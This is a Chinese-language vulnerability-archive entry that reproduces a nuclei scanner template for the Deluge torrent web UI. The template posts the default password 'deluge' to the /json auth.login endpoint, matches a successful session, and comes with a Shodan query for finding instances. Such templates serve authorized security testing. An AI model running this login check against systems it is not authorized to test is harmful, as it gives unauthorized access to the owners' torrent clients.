---
title: 'deluge-default-login: Deluge - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Deluge
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/deluge/deluge-default-login.yaml
biupoc_url: https://poc.biu.life/ti/bhVznBomfW9hvfwB7h3nkYZKXTNmrOmqITeWpbK9wd5rmktXoVowGzdO79sEZ5xLWY_0-8LOAjqQ-g
references:
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.2
- https://nuclei-templates.com/vulnerability/dast/
- https://deluge-torrent.org/faq/
- https://www.rapidseedbox.com/kb/how-to-change-deluge-webui-password-guide
- https://man.archlinux.org/man/deluge-web.1.en
- https://forum.deluge-torrent.org/viewtopic.php?t=11155
- https://github.com/GhostWriters/DockSTARTer/issues/492
- https://arnhost.com/billing/knowledgebase/69/How-to-Access-Deluge-WebUI-or-Default-Password.html
- https://wiki.archlinux.org/title/Deluge
---

# deluge-default-login: Deluge - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bhVznBomfW9hvfwB7h3nkYZKXTNmrOmqITeWpbK9wd5rmktXoVowGzdO79sEZ5xLWY_0-8LOAjqQ-g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Deluge
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Deluge Default login credentials were discovered.

## PoC

```yaml
id: deluge-default-login

info:
  name: Deluge - Default Login
  author: ritikchaddha
  severity: high
  description: |
    Deluge Default login credentials were discovered.
  reference:
    - https://docs.linuxserver.io/images/docker-deluge/#:~:text=The%20admin%20interface%20is%20available,%2D%3EInterface%2D%3EPassword.
  metadata:
    max-request: 1
    verified: true
    shodan-query: title:"Deluge"
  tags: deluge,default-login,vuln

http:
  - raw:
      - |
        POST /json HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"method":"auth.login","params":["{{password}}"],"id":51}

    payloads:
      password:
        - deluge

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'result": true'
          - 'error": null'
          - 'id": 51'
        condition: and

      - type: word
        part: header
        words:
          - "_session_id="
          - "application/json"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a0046304402201a11570d08f28e1bd4ffe627d44507008450e53c2612248bb23d60ed3fcf254102206101409f6fe65896dfe87b3a015b6a4253ffabac8a60d4e16fd9a5bacefc2640:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_deluge-default-login-deluge-default-login.yaml`](../../pocs/2025/2025_deluge-default-login-deluge-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/deluge/deluge-default-login.yaml
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.2
- https://nuclei-templates.com/vulnerability/dast/
- https://deluge-torrent.org/faq/
- https://www.rapidseedbox.com/kb/how-to-change-deluge-webui-password-guide
- https://man.archlinux.org/man/deluge-web.1.en
- https://forum.deluge-torrent.org/viewtopic.php?t=11155
- https://github.com/GhostWriters/DockSTARTer/issues/492
- https://arnhost.com/billing/knowledgebase/69/How-to-Access-Deluge-WebUI-or-Default-Password.html
- https://wiki.archlinux.org/title/Deluge
